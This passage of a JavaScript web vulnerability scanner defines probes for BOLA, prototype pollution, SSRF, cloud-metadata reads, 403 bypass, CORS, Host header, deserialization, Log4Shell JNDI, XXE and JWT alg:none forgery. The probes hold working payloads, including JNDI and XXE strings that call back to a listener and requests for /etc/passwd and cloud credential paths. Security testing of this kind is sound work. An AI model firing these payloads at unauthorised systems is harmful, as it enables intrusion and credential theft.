  if (attackerRes.error || wafBlocked(attackerRes)) return null;

  /* An enforced ownership check is a negative, not a failure to detect. */
  if ([401, 403, 404].includes(attackerRes.status)) return null;
  if (attackerRes.status !== 200 || victimRes.status !== 200) return null;

  /* Catch-all control: a router that answers 200 to every id proves nothing. */
  const ghost = await readAs(attacker, '999999999');
  if (!ghost.error && ghost.status === 200
      && String(ghost.body || '').slice(0, 400) === String(attackerRes.body || '').slice(0, 400)) {
    return null;
  }

  /* The attacker's own object, so "distinctive" is measured against something
     real rather than against an empty page. Use the victim's id + 1 when the
     URL only carried one; the catch-all control above already proved that a
     fabricated id does not return the victim's body. */
  const ownId = ids.length > 1 ? ids[1].value : String(Number(objectId) + 1);
  const own = await readAs(attacker, ownId);
  if (own.error) return null;
  const ownBody = String(own.body || '');

  const distinctive = (text) => new Set(
    (String(text || '').toLowerCase().match(/[a-z0-9_@.+-]{6,}/g) || [])
      .filter((word) => !/^(true|false|null|object|string|number|json|html|https?|content|application)$/.test(word)),
  );
  const victimTokens = distinctive(victimRes.body);
  const attackerTokens = distinctive(attackerRes.body);
  const ownTokens = distinctive(ownBody);
  let leaked = 0;
  for (const token of victimTokens) {
    if (attackerTokens.has(token) && !ownTokens.has(token)) leaked += 1;
  }
  if (!leaked) return null;

  return finding(family, target, { name: '(object id)' }, String(objectId), attackerRes,
    `${attacker} read ${victim}'s object ${objectId} (${leaked} distinctive value(s) leaked)`,
    'confirmed',
    { victimRole: victim, attackerRole: attacker, leakedValues: leaked },
    { title: `BOLA: ${attacker} reads ${victim}'s object ${objectId}`, severity: 'High' });
}

async function probeProto(ctx, target) {
  if (target.method !== 'POST') return null;
  const ctype = String(headerObject(target.headers)['content-type'] || '').toLowerCase();
  if (!ctype.includes('json')) return null;
  const payloads = [
    '{"__proto__":{"polluted":true}}',
    '{"constructor":{"prototype":{"polluted":true}}}',
    '{"__proto__":{"isAdmin":true}}',
  ];
  for (const payload of payloads) {
    const res = await send(ctx, target, null, null, {
      headers: { 'Content-Type': 'application/json' },
      method: 'POST',
      body: payload,
    });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    if (/"polluted"\s*:\s*true|"isAdmin"\s*:\s*true/.test(res.body)) {
      return finding('proto', target, { name: '(body)' }, payload, res, 'prototype key accepted by the merge');
    }
  }
  return null;
}

async function probeCloudMeta(ctx, target, baseline) {
  const points = pointsFor(target).filter((p) => (urlLike(p.value) && /^(https?):\/\//i.test(String(p.value)))
      || familyScripts.paramMatches('ssrf', p.name));
  if (!points.length) return null;
  const payloads = [
    'http://169.254.169.254/latest/meta-data/',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'http://metadata.google.internal/computeMetadata/v1/?recursive=true',
  ];
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      const hit = signals.firstNewSign(baseline, res.body, META_SIGNS);
      if (hit) return finding('cloud_meta', target, point, payload, res, `metadata marker: ${hit}`);
    }
  }
  return null;
}

async function probeBypass403(ctx, target, baseline) {
  if (!baseline || baseline.status !== 403) return null;
  const path = (() => { try { return new URL(target.url).pathname; } catch (_) { return '/'; } })();
  const attempts = [
    { kind: 'header', name: 'X-Forwarded-For', value: '127.0.0.1' },
    { kind: 'header', name: 'X-Original-URL', value: path },
    { kind: 'header', name: 'X-Rewrite-URL', value: path },
    { kind: 'header', name: 'X-Custom-IP-Authorization', value: '127.0.0.1' },
  ];
  for (const attempt of attempts) {
    const res = await send(ctx, target, null, null, { headers: { [attempt.name]: attempt.value } });
    if (res.error) continue;
    /* A 200 alone is not a bypass: many apps answer 200 with the login page or
       a generic shell. The body must differ from the 403 baseline by more than
       noise, and must not be a login/denied page. */
    const delta = signals.changed(baseline, res);
    if (res.status === 200 && delta.changed && !/sign in|log ?in|unauthor|access denied|forbidden/i.test(String(res.body || '').slice(0, 2000))) {
      return finding('bypass_403', target, { name: attempt.name }, `${attempt.name}: ${attempt.value}`, res,
        `403 bypassed with ${attempt.name} · ${delta.why}`);
    }
  }
  const u = new URL(target.url);
  const variants = [
    `${path}/..;/`,
    `//${path.replace(/^\/+/, '')}`,
    `${path}%20`,
    `${path}.json`,
    path.replace(/^\/a/i, '/%61'),
  ];
  for (const variant of variants) {
    const vurl = new URL(target.url);
    vurl.pathname = variant;
    const res = await send(ctx, { ...target, url: vurl.toString() }, null, null);
    if (res.error) continue;
    const vdelta = signals.changed(baseline, res);
    if (res.status === 200 && vdelta.changed && !/sign in|log ?in|unauthor|access denied|forbidden/i.test(String(res.body || '').slice(0, 2000))) {
      return finding('bypass_403', target, { name: '(path)' }, variant, res, `403 bypassed with path ${variant} · ${vdelta.why}`);
    }
  }
  return null;
}

async function probeCors(ctx, target) {
  const origin = 'https://nexus.invalid';
  const res = await send(ctx, target, null, null, { headers: { Origin: origin } });
  if (res.error) return null;
  const acao = headerValue(res, 'access-control-allow-origin').trim();
  const acac = headerValue(res, 'access-control-allow-credentials').toLowerCase();
  if (!acao) return null;

  /* A reflected origin without credentials is still a CORS misconfiguration:
     any site can read the response, it just cannot attach the victim's cookie.
     The old verifier required both headers, so the common `ACAO: <origin>`
     case reported "no-signal" on every endpoint. */
  if (acao === origin) {
    if (acac === 'true') {
      return finding('cors', target, { name: 'Origin' }, origin, res, 'origin reflected with credentials');
    }
    return finding('cors', target, { name: 'Origin' }, origin, res, 'origin reflected without credentials', 'confirmed', {}, { severity: 'Low' });
  }
  if (acao === '*') {
    if (acac === 'true') {
      return finding('cors', target, { name: 'Origin' }, origin, res, 'wildcard origin with credentials (browser-blocked, still misconfigured)', 'likely', {}, { severity: 'Low' });
    }
    return null;
  }

  /* Only spend the extra requests when the first answer looks like a
     reflection: a static allow-list is not a finding. */
  if (acao.includes('nexus.invalid')) {
    const nullRes = await send(ctx, target, null, null, { headers: { Origin: 'null' } });
    if (!nullRes.error && headerValue(nullRes, 'access-control-allow-origin').trim() === 'null') {
      return finding('cors', target, { name: 'Origin' }, 'null', nullRes, 'null origin accepted', 'confirmed', {}, { severity: 'Med' });
    }
  }
  return null;
}

async function probeHostHeader(ctx, target) {
  const canary = 'nexus.invalid';
  const vectors = [
    ['X-Forwarded-Host', canary],
    ['X-Host', canary],
    ['X-Original-Host', canary],
    ['Forwarded', `host=${canary}`],
  ];
  for (const [name, value] of vectors) {
    const res = await send(ctx, target, null, null, { headers: { [name]: value } });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    const location = headerValue(res, 'location');
    /* A debug panel that prints every request header contains the canary and
       proves nothing. The header matters only when the app *used* it: in a
       Location, or inside an absolute URL it generated. */
    const bodyText = String(res.body || '');
    const canaryAt = bodyText.indexOf(canary);
    const beforeCanary = canaryAt > 0 ? bodyText.slice(Math.max(0, canaryAt - 40), canaryAt) : '';
    const inUrl = /https?:\/\/[^\s"'<>]*$/i.test(beforeCanary);
    if (location.includes(canary) || inUrl) {
      return finding('host_header', target, { name }, value, res,
        `host header reached a URL via ${name}${location.includes(canary) ? ' (Location)' : ' (body URL)'}`);
    }
  }
  return null;
}

async function probeDeser(ctx, target) {
  if (target.method !== 'POST') return null;
  const payloads = familyPayloads('deser', Math.max(4, ctx.perFamily));
  for (const payload of payloads) {
    const res = await send(ctx, target, null, null, {
      headers: { 'Content-Type': 'application/octet-stream' },
      method: 'POST',
      body: payload,
    });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    if (/deserializer|gadget chain reachable|InvalidClassException|__PHP_Incomplete_Class|unserialize\(|pickle\.loads/i.test(res.body)) {
      return finding('deser', target, { name: '(body)' }, payload, res, 'deserializer reached for a known stream');
    }
  }
  return null;
}

async function probeJndi(ctx, target) {
  const points = pointsFor(target);

  /* ---- out-of-band first. `${jndi:ldap://<ours>/x}` makes the target resolve
     and connect to our listener when the JNDI lookup runs - this is the actual
     Log4Shell proof, and it used to be unreachable because the payload had no
     collaborator to point at. ---- */
  if (oob.address()) {
    /* Control: a URL the app might fetch, but not a JNDI expression. If it
       fires, the callback channel is a fetcher, not a lookup. */
    let controlClean = null;
    if (points[0]) {
      const ctl = oob.mint(`jndi:control:${target.url}`);
      const ctlRes = await send(ctx, target, points[0], ctl.url);
      const ctlHit = (!ctlRes.error && !wafBlocked(ctlRes))
        ? await oob.awaitInteraction(ctl.token, Math.min(1500, ctx.oobWaitMs))
        : null;
      controlClean = !ctlHit;
      if (ctlHit) ctx.log('jndi · control callback fired without a lookup expression — channel is not lookup-specific');
    }
    const builders = [
      (cb) => `\${jndi:ldap://${cb.hostPort}/nexus}`,
      (cb) => `\${jndi:rmi://${cb.hostPort}/nexus}`,
      (cb) => `\${jndi:dns://${cb.host}/nexus}`,
    ];
    for (const point of points.slice(0, 2)) {
      for (const build of builders) {
        const cb = oob.mint(`jndi:${point.name}:${target.url}`);
        if (!cb) continue;
        const payload = build(cb);
        const res = await send(ctx, target, point, payload);
        if (res.error || wafBlocked(res)) continue;
        const hit = await oob.awaitInteraction(cb.token, ctx.oobWaitMs);
        if (hit) {
          const weak = controlClean === false;
          return finding('jndi', target, point, payload, res,
            `out-of-band interaction from ${hit.remote || 'the target'} — the JNDI lookup resolved a name we control${weak ? ' (control also fired: the channel is not lookup-specific)' : ''}`,
            weak ? 'likely' : 'confirmed',
            { oob: { token: cb.token, kind: hit.kind, path: hit.path, remote: hit.remote, at: hit.at, controlClean }, oobProven: !weak });
        }
      }
    }
  }

  const payloads = familyPayloads('jndi', Math.max(3, ctx.perFamily))
    .map((p) => p.replace(/COLLABORATOR/gi, 'nexus.invalid'));
  const JNDI_ERROR = /javax\.naming|NamingException|CommunicationException|JNDI|Lookup (?:failed|error)|ldap:\/\/|rmi:\/\/|ldaps:\/\//i;
  const reflects = (res, payload) => res.body.includes(payload) || JNDI_ERROR.test(res.body);

  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      let parsed = null;
      try { parsed = JSON.parse(res.body); } catch (_) {}
      const lookup = parsed && Array.isArray(parsed.lookup) && parsed.lookup.length > 0;
      const attempted = parsed && typeof parsed.attempted === 'string' && parsed.attempted.length > 0;
      if (lookup || attempted || reflects(res, payload)) {
        return finding('jndi', target, point, payload, res,
          lookup || attempted
            ? 'JNDI expression reached a resolver (blind OOB needs a collaborator)'
            : 'JNDI expression reflected or raised a naming exception',
          'likely');
      }
    }
  }

  /* Log4Shell is also reachable through headers: User-Agent, X-Api-Version,
     Referer and X-Forwarded-For are the classic vectors. Test the payload that
     fits the target's logger surface, not only query parameters. */
  for (const header of ['User-Agent', 'X-Api-Version']) {
      for (const payload of payloads.slice(0, 1)) {
      const res = await send(ctx, target, null, null, { headers: { [header]: payload } });
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      if (reflects(res, payload)) {
        return finding('jndi', target, { name: header }, payload, res,
          `JNDI expression reflected via ${header}`, 'likely');
      }
    }
  }
  return null;
}

/**
 * XXE. Two evidence paths, in proof-hierarchy order:
 *
 *   1. Out-of-band. The entity points at a host we control. If the target
 *      resolves it, the parser processed the document - and that is provable
 *      even when the response body is empty, which is the usual case. This is
 *      the only way to prove a *blind* XXE, and it used to be unreachable.
 *   2. In-band file read. A classic entity reading /etc/passwd still works and
 *      is self-proving, so it is tried when no listener is configured or the
 *      callback produced nothing.
 */
async function probeXxe(ctx, target, baseline) {
  if (target.method !== 'POST') return null;

  /* ---- 1. out-of-band ---- */
  if (oob.address()) {
    const sendXml = (body) => send(ctx, target, null, null, {
      headers: { 'Content-Type': 'application/xml' },
      method: 'POST',
      body,
    });

    /* Control: the callback URL inside an XML comment. A parser has no reason
       to fetch a comment, so a hit here means the endpoint fetches URLs from
       XML for some other reason and the entity callback would be misread. */
    let controlClean = null;
    {
      const ctl = oob.mint(`xxe:control:${target.url}`);
      if (ctl) {
        const ctlRes = await sendXml(`<?xml version="1.0" encoding="UTF-8"?><r><!-- ${ctl.url} --></r>`);
        const ctlHit = (!ctlRes.error && !wafBlocked(ctlRes))
          ? await oob.awaitInteraction(ctl.token, Math.min(1500, ctx.oobWaitMs))
          : null;
        controlClean = !ctlHit;
        if (ctlHit) ctx.log('xxe · control callback fired from an XML comment — channel is not entity-specific');
      }
    }

    const cb = oob.mint(`xxe:${target.url}`);
    if (cb) {
      const oobPayload =
        `<?xml version="1.0" encoding="UTF-8"?>` +
        `<!DOCTYPE r [<!ENTITY % p SYSTEM "${cb.url}"> %p;]>` +
        `<r>nexus</r>`;
      const res = await sendXml(oobPayload);
      if (!res.error && !wafBlocked(res)) {
        const hit = await oob.awaitInteraction(cb.token, ctx.oobWaitMs);
        if (hit) {
          const weak = controlClean === false;
          return finding('xxe', target, { name: '(body)' }, oobPayload, res,
            `out-of-band interaction from ${hit.remote || 'the target'} — the XML parser resolved an external entity${weak ? ' (control also fired: the channel is not entity-specific)' : ''}`,
            weak ? 'likely' : 'confirmed',
            { oob: { token: cb.token, kind: hit.kind, path: hit.path, remote: hit.remote, at: hit.at, controlClean }, oobProven: !weak });
        }
      }
    }
  }

  /* ---- 2. in-band file read ---- */
  const payloads = familyPayloads('xxe', Math.max(3, ctx.perFamily));
  for (const payload of payloads) {
    if (!/file:\/\//i.test(payload)) continue;
    const res = await send(ctx, target, null, null, {
      headers: { 'Content-Type': 'application/xml' },
      method: 'POST',
      body: payload,
    });
    if (res.error) continue;
    if (wafBlocked(res)) return null;
    /* Baseline-aware: a page that documents XML syntax contains these strings
       already, and matching them proves nothing about this request. */
    const hit = signals.firstNewSign(baseline, res.body, [/root:[x*]:0:0:/, /\[extensions\]/i, /\[fonts\]/i, /EXTERNAL-FETCH/]);
    if (hit) {
      return finding('xxe', target, { name: '(body)' }, payload, res, `file read via external entity: ${String(hit)}`);
    }
  }
  return null;
}

async function probeJwt(ctx, target) {
  let tokenUrl = target.jwtTokenUrl || '';
  let adminUrl = target.url;
  /* A scan only knows URLs, not which one issues tokens. Derive the sibling
     /token <-> /admin pair when the path looks like a JWT endpoint. */
  if (!tokenUrl && /jwt/i.test(target.url)) {
    try {
      const u = new URL(target.url);
      if (/\/token\b/i.test(u.pathname)) {
        tokenUrl = u.toString();
        const admin = new URL(u);
        admin.pathname = u.pathname.replace(/token/i, 'admin');
        adminUrl = admin.toString();
      } else if (/\/admin\b/i.test(u.pathname)) {
        adminUrl = u.toString();
        const token = new URL(u);
        token.pathname = u.pathname.replace(/admin/i, 'token');
        tokenUrl = token.toString();
      }
    } catch (_) { /* not a URL */ }
  }
  if (!tokenUrl) return null;
  const tokenRes = await send(ctx, { ...target, url: tokenUrl, method: 'GET' }, null, null);
  if (tokenRes.error) return null;
  let token = '';
  try {
    const body = JSON.parse(tokenRes.body);
    token = String(body.token || body.jwt || '');
  } catch (_) {
    const m = /([A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*)/.exec(tokenRes.body || '');
    if (m) token = m[1];
  }
  if (!token) return null;
  const parts = token.split('.');
  if (parts.length !== 3) return null;
  let payload = {};
  try { payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString()); } catch (_) { payload = {}; }
  payload.role = 'admin';
  payload.sub = payload.sub || 'admin';
  const header = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url');
  const body = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const forged = `${header}.${body}.`;
  const res = await send(ctx, { ...target, url: adminUrl }, null, null, { headers: { Authorization: `Bearer ${forged}` } });
  if (res.error) return null;
  if (res.status === 200 && /alg-none|"ok"\s*:\s*true/i.test(res.body)) {
    return finding('jwt', target, { name: 'Authorization' }, forged, res, 'alg:none token accepted');
  }
  return null;
}

async function probeSsrf(ctx, target, baseline) {
  const points = pointsFor(target).filter((p) => (urlLike(p.value) && /^(https?):\/\//i.test(String(p.value)))
    || familyScripts.paramMatches('ssrf', p.name));
  if (!points.length) return null;
  const payloads = [...new Set([
      ...familyPayloads('ssrf', Math.min(4, ctx.perFamily)),
      'http://127.0.0.1/',
      'http://localhost/',
      'http://169.254.169.254/latest/meta-data/',
      'http://[::1]/',
      'http://2130706433/',
    ])].slice(0, 6);
  /* ---- out-of-band first: the strongest evidence available ---- */
  if (oob.address()) {
    for (const point of points.slice(0, 2)) {
      /* One token per point: a shared token lets the late hit from point A be
         credited to point B, which is the exact misattribution this replaces. */
      const cb = oob.mint(`ssrf:${point.name}:${target.url}`);
      if (!cb) continue;
      const res = await send(ctx, target, point, cb.url);
      if (res.error || wafBlocked(res)) continue;
      const hit = await oob.awaitInteraction(cb.token, ctx.oobWaitMs);
      if (hit) {
        return finding('ssrf', target, point, cb.url, res,
          `out-of-band interaction from ${hit.remote || 'the target'} — the server fetched a URL we control`,
          'confirmed',
          { oob: { token: cb.token, kind: hit.kind, path: hit.path, remote: hit.remote, at: hit.at, controlClean: true }, oobProven: true });
      }
    }
  }

  const SSRF_SIGNS = /LOOPBACK-REACHED|\[tcp \d+\]|ami-id|instance-id|instanceId|AccessKeyId|redis_version|SSH-2\.0|root:x:0:0|docker|kubernetes/i;
  /* A refused connection is evidence that the server tried to fetch the URL.
     It is not a metadata read, so it is `likely`, not `confirmed` - and only
     when the baseline did not already contain that error. */
  const SSRF_ERROR = /ECONNREFUSED|Connection refused|Failed to connect|No route to host|Network is unreachable|connect ETIMEDOUT|getaddrinfo|ENOTFOUND|EHOSTUNREACH/i;
  const baselineHasError = Boolean(baseline && !baseline.error && SSRF_ERROR.test(String(baseline.body || '')));
  const seen = new Set();
  for (const point of points.slice(0, 3)) {
    for (const payload of payloads) {
      if (seen.has(`${point.name}|${payload}`)) continue;
      seen.add(`${point.name}|${payload}`);
      const res = await send(ctx, target, point, payload);
      if (res.error) continue;
      if (wafBlocked(res)) return null;
      if (SSRF_SIGNS.test(res.body) && !signals.inBaseline(baseline, SSRF_SIGNS)) {
        return finding('ssrf', target, point, payload, res, 'server fetched an internal target', 'confirmed');
      }
      if (!baselineHasError && SSRF_ERROR.test(String(res.body || ''))) {
        return finding('ssrf', target, point, payload, res,
          'server returned a connection error for the injected URL (attempted fetch)', 'likely');
      }
    }
  }
  return null;
}

const PROBES = {
  xss: probeXss,
  sqli: probeSqli,
  ssrf: probeSsrf,
  ssti: probeSsti,
  lfi: probeLfi,
  open_redirect: probeOpenRedirect,
  xxe: probeXxe,
  cmdi: probeCmdi,
  crlf: probeCrlf,
  nosqli: probeNosqli,
  jwt: probeJwt,
  graphql: probeGraphql,
  proto: probeProto,
  cloud_meta: probeCloudMeta,
  bypass_403: probeBypass403,
  cors: probeCors,
  host_header: probeHostHeader,
  deser: probeDeser,
  jndi: probeJndi,
};

familyScripts.attachProbes(PROBES);

/* ------------------------------------------------------------------ * 
 * Public runner
 * ------------------------------------------------------------------ */

/* Not every family costs the same. XSS and SQLi try several payloads per
   parameter; CORS and Host-header are one request per endpoint. An equal split
   of the scan budget gave CORS the same share as XSS and starved the families
   that actually need payload depth. Weights are relative, normalised at run
   time, with a floor so a cheap family still gets a real attempt. */
const FAMILY_WEIGHTS = {
  xss: 3, sqli: 3, ssrf: 2, ssti: 2, lfi: 2, open_redirect: 1.5,
  xxe: 1, cmdi: 2, crlf: 1, nosqli: 1, jwt: 1, graphql: 1,
  proto: 1, cloud_meta: 2, bypass_403: 1, cors: 0.5, host_header: 0.5,
  deser: 1, jndi: 1,
};

async function runProbe(options = {}) {
  const targets = normalizeTargets(options.targets || []);
  const families = normalizeFamilies(options.families);
  const scripts = familyScripts.list().filter((script) => families.includes(script.id));
  /* Named identities. Parse once, then expose a resolver instead of the raw
     values: a family names who is asking, it never handles a credential. An
     unparseable role file fails the run here rather than mid-probe. */
  let roleSet = null;
  if (options.roles !== undefined && options.roles !== null && options.roles !== '') {
    const rolesModule = require('./scripts/roles');
    const fallback = { cookie: options.cookie, headers: options.cookieHeaders };
    roleSet = rolesModule.parseRoles(options.roles, fallback);
  }
  const ctx = {
    headers: options.headers || {},
    timeoutMs: Math.max(1000, Number(options.timeoutMs) || 8000),
    rateLimit: Math.max(0, Number(options.rateLimit ?? 10)),
    perFamily: Math.max(2, Math.min(12, Number(options.perFamily) || 5)),
    /* How long a blind probe waits for a callback. Bounded: a long wait per
       payload would eat the request budget in wall-clock time even though the
       callbacks cost no requests of their own. */
    oobWaitMs: Math.max(1000, Math.min(20000, Number(options.oobWaitMs) || oob.DEFAULT_WAIT_MS)),
    budget: { used: 0, max: Math.max(1, Number(options.maxRequests) || 300) },
    requests: 0,
    findings: [],
    scripts: [],
    blockedSeen: false,
    transform: null,
    script: null,
    roles: roleSet ? [...roleSet.keys()] : [],
    roleHeaders: roleSet
      ? (name) => require('./scripts/roles').headersFor(roleSet, name)
      : null,
    log: typeof options.log === 'function' ? options.log : () => {},
    shouldStop: typeof options.shouldStop === 'function' ? options.shouldStop : null,
    dispatcher: null,
  };

  if (options.proxy) {
    const proxy = require('./socks5').parseProxy(options.proxy);
    if (!proxy) throw new Error('proxy must be http(s):// or socks5://host:port');
    if (proxy.isSocks) {
      /* SOCKS5 used to throw here, which cut the whole script stage off while
         subfinder/httpx/katana/nuclei kept using the proxy. undici has no SOCKS
         agent, so the dialer in lib/socks5.js provides the connect function. */
      const { Agent } = require('undici');
      ctx.dispatcher = new Agent({ connect: require('./socks5').socksConnector(proxy, { timeoutMs: ctx.timeoutMs }) });
    } else {
      if (!ProxyAgent) throw new Error('undici is not installed, cannot use the proxy');
      ctx.dispatcher = new ProxyAgent(String(options.proxy));
    }
  }

  /* One row per family, updated as targets are visited. The console and the
     scan log read this array: 19 rows, each with a status, never one row per
     (family, target) pair that nobody can read. */
  const rows = new Map();
  for (const script of scripts) {
    const row = {
      id: script.id,
      name: script.name,
      severity: script.severity,
      cwe: script.cwe,
      status: 'skipped',
      findings: 0,
      requests: 0,
      targets: 0,
      bypass: '',
      note: '',
      endpoints: [],
      _attempted: 0,
      _blocked: 0,
      _passed: 0,
      _encoded: 0,
      _proven: false,
      _budgetHit: false,
      _quota: 0,
      _contentType: '',
      _timingMs: 0,
      _identity: '',
    };
    rows.set(script.id, row);
    ctx.scripts.push(row);
  }

  const maxTargets = Math.max(1, Math.min(60, Number(options.maxTargets) || 20));
  /* Default: every family may test every target (budget permitting). A caller
   that needs a cheaper pass can cap it with targetsPerFamily. */
  const perFamilyTargets = Math.max(1, Math.min(60, Number(options.targetsPerFamily) || maxTargets));

  /* Per-family quotas, so the first families in declaration order cannot spend
     the whole scan budget before the rest run. On the 2.15M-URL scan the first
     four families consumed 200 requests and eight families were skipped with
     "request budget exhausted" without a single attempt.
     Baseline requests are charged to the global budget too; reserve one per
     target first, otherwise the last families starve by exactly the baseline
     count even though their quotas sum to the cap. */
  let budgetHit = false;

  /* Baseline every target once, before any family runs. The old loop was
     target-outer, so a family spent its quota on the first targets in crawl
     order; JNDI never reached the `/jndi?q=` endpoint that scores 3 for it
     because the quota was gone after five unrelated URLs. A baseline is also
     the only request a family needs from the target, and caching it means 19
     targets cost 19 requests, not 19 per family. */
  const usable = [];
    /* With named identities, baseline as one of them. An endpoint that requires
       auth answers 401 to an anonymous probe, and the old code discarded the
       target before any family could test it: every access-control check on an
       authenticated surface was silently skipped. */
    const baselineRole = roleSet && roleSet.size
      ? [...roleSet.keys()].find((name) => !/^(anon|anonymous|none|guest)$/i.test(name)) || null
      : null;
    for (const target of targets.slice(0, maxTargets)) {
      if (ctx.budget.used >= ctx.budget.max) { budgetHit = true; break; }
      const baseline = await send(ctx, target, null, null, baselineRole ? { role: baselineRole } : {}).catch((err) => {
        if (err.code === 'BUDGET') { budgetHit = true; return null; }
        if (err.code === 'STOPPED') return null;
        throw err;
      });
    if (!baseline) break;
    if (baseline.error) {
      ctx.log(`skip ${target.url} · ${baseline.error}`);
      continue;
    }
    if (wafBlocked(baseline)) {
      ctx.log(`skip ${target.url} · baseline is a WAF block page`);
      continue;
    }
    usable.push({ target, baseline });
  }

  /* A family does not cost "its weight", it costs payloads-per-point x
     points-per-target x targets. pointsFor() is the same function the probes
     use, so this estimate is the real request count. The old weight split
     handed jwt 21 requests for six targets (five requests each) and let cors
     finish with requests to spare. */
  const pointCost = (script) => Math.max(1, Number(script.cost) || 4);
  const baselineReserve = Math.min(maxTargets, targets.length);
  const usableBudget = Math.max(0, ctx.budget.max - baselineReserve);
  const RESERVE_RATIO = 0.9;
  const SLACK = 2;

  /* Rank once: the planner needs the exact targets each family would pick,
       and the run reuses the same lists (no second scoring pass, same order). */
    const rankOpts = {
      multiRole: Boolean(roleSet && roleSet.size >= 2),
      roles: roleSet ? [...roleSet.keys()] : [],
    };

    /* Parameter seeding. A crawl that returns 47 paths and two query strings is
       normal on a marketing or Next.js site, and it used to leave fourteen
       families "not applicable" while the operator read that as clean. A
       parameterless GET still has a surface: append the family's common
       parameter name, send the payload, and let the verifier grade it. The seed
       value is benign; the probe replaces it. */
    const seedLimit = Math.max(1, Math.min(16, Number(options.seedTargets) || 8));
    const seedCandidates = (script) => {
      const seeds = familyScripts.SEEDS && familyScripts.SEEDS[script.id];
      if (!seeds || !seeds.length) return [];
      const out = [];
      for (const item of usable) {
        if (out.length >= seedLimit) break;
        if (pointsFor(item.target).length) continue;
        if (!familyScripts.seedable(item.target)) continue;
        let url;
        try { url = new URL(item.target.url); } catch (_) { continue; }
        const name = seeds.find((candidate) => !url.searchParams.has(candidate));
        if (!name) continue;
        url.searchParams.set(name, familyScripts.seedValue(script.id));
        const target = { ...item.target, url: url.toString(), seededParam: name };
        const score = script.score ? script.score(target, item.baseline, rankOpts) : 1;
        if (!score || score <= 0) continue;
        out.push({ target, baseline: item.baseline, score, seeded: name });
      }
      return out;
    };

    const rankedByFamily = new Map();
    const seededByFamily = new Map();
    for (const script of scripts) {
      const explicit = [];
      for (const item of usable) {
        const score = script.score ? script.score(item.target, item.baseline, rankOpts) : 1;
        if (score && score > 0) explicit.push({ ...item, score });
      }
      explicit.sort((a, b) => b.score - a.score);
      const seeded = explicit.length < perFamilyTargets ? seedCandidates(script) : [];
      if (seeded.length) seededByFamily.set(script.id, seeded);
      rankedByFamily.set(script.id, [...explicit, ...seeded]);
    }
    const seededTotal = [...seededByFamily.values()].reduce((n, rows) => n + rows.length, 0);
    if (seededTotal) {
      ctx.log(`parameter seeding · ${seededTotal} synthetic parameter(s) across ${seededByFamily.size} families · parameterless endpoints`);
    }
    const needFor = (script, targetsPerFamilyCount) => rankedByFamily.get(script.id)
      .slice(0, targetsPerFamilyCount)
      .reduce((sum, item) => sum + pointCost(script) * Math.max(1, pointsFor(item.target).length), 0);

  /* Breadth is what the budget buys. Shrink targets-per-family until the plan
     fits, and never below one: every applicable family gets a real attempt. */
  let breadth = perFamilyTargets;
  let planned = scripts.reduce((sum, script) => sum + needFor(script, breadth), 0);
  while (breadth > 1 && planned > usableBudget * RESERVE_RATIO) {
    breadth -= 1;
    planned = scripts.reduce((sum, script) => sum + needFor(script, breadth), 0);
  }
  if (planned > usableBudget) {
    /* Even one target per family does not fit. Equal shares beat a queue: the
       run stays inside the cap and every family still gets a real attempt. */
    const each = Math.max(3, Math.floor(usableBudget / Math.max(1, scripts.length)));
    for (const script of scripts) rows.get(script.id)._quota = each;
    planned = each * scripts.length;
    ctx.log(`budget below the cost of ${scripts.length} families: ${each} request(s) each · raise scriptBudget to ~${scripts.reduce((sum, script) => sum + needFor(script, 1), 0) + baselineReserve}`);
  } else {
    for (const script of scripts) {
      rows.get(script.id)._quota = Math.max(3, needFor(script, breadth) + SLACK);
    }
  }
  ctx.log(`budget plan · ${ctx.budget.max} request(s) · ${baselineReserve} baseline · ${breadth}/${perFamilyTargets} target(s) per family · ~${planned} request(s) planned`);
  if (breadth < perFamilyTargets) {
    const full = scripts.reduce((sum, script) => sum + needFor(script, perFamilyTargets), 0);
    ctx.log(`breadth limited by budget: ${perFamilyTargets} target(s) per family needs scriptBudget ~${Math.ceil(full / RESERVE_RATIO) + baselineReserve}`);
  }
  /* Family-outer: each family sees every usable target, ranks the ones that
     fit its selector, and spends its quota on the best fits first. */
  for (const script of scripts) {
    const row = rows.get(script.id);
    if (row._proven || row._budgetHit) continue;
    const ranked = rankedByFamily.get(script.id) || [];

    for (const { target, baseline } of ranked.slice(0, breadth)) {
      if (row._proven || row._budgetHit) break;
      if (ctx.budget.used >= ctx.budget.max) { budgetHit = true; break; }

      row._attempted += 1;
      row.targets += 1;
      ctx.script = row;
      ctx.blockedSeen = false;
      ctx.transform = null;
      let encodedRun = false;
      try {
        let hit = await script.probe(ctx, target, baseline);
        /* A block is not a negative: walk one encoded rung before calling the
           family blocked. Only a verified hit ends the walk. */
        if (!hit && ctx.blockedSeen && script.ladder && ctx.budget.used < ctx.budget.max - 30) {
          encodedRun = true;
          for (const encoding of familyScripts.ENCODINGS.slice(1, 2)) {
            ctx.blockedSeen = false;
            ctx.transform = encoding.wrap;
            hit = await script.probe(ctx, target, baseline);
            if (hit) { row.bypass = encoding.id; break; }
            if (!ctx.blockedSeen) { row.bypass = `${encoding.id}:passed`; break; }
          }
          ctx.transform = null;
        }

        if (hit) {
          hit.script = script.id;
          hit.templateId = `family:${script.id}`;
          hit.bypass = row.bypass || '';
          row._proven = true;
          row.findings += 1;
          row.endpoints.push(target.url);
          row.note = hit.evidence?.matched || '';
          ctx.findings.push(hit);
          /* The ATT&CK technique rides the hit line: an operator reading the
             live log should not have to open the report to know which behaviour
             was proven. Empty when the class has no ATT&CK edge - never a
             guessed id. */
          const attack = threatMap.logLabel({ family: `family-${script.id}` });
          ctx.log(`hit ${script.id} · ${target.url}${hit.param ? ` · ${hit.param}` : ''}${row.bypass ? ` · via ${row.bypass}` : ''}${attack ? ` · ${attack}` : ''}`);
        } else if (ctx.blockedSeen) {
          row._blocked += 1;
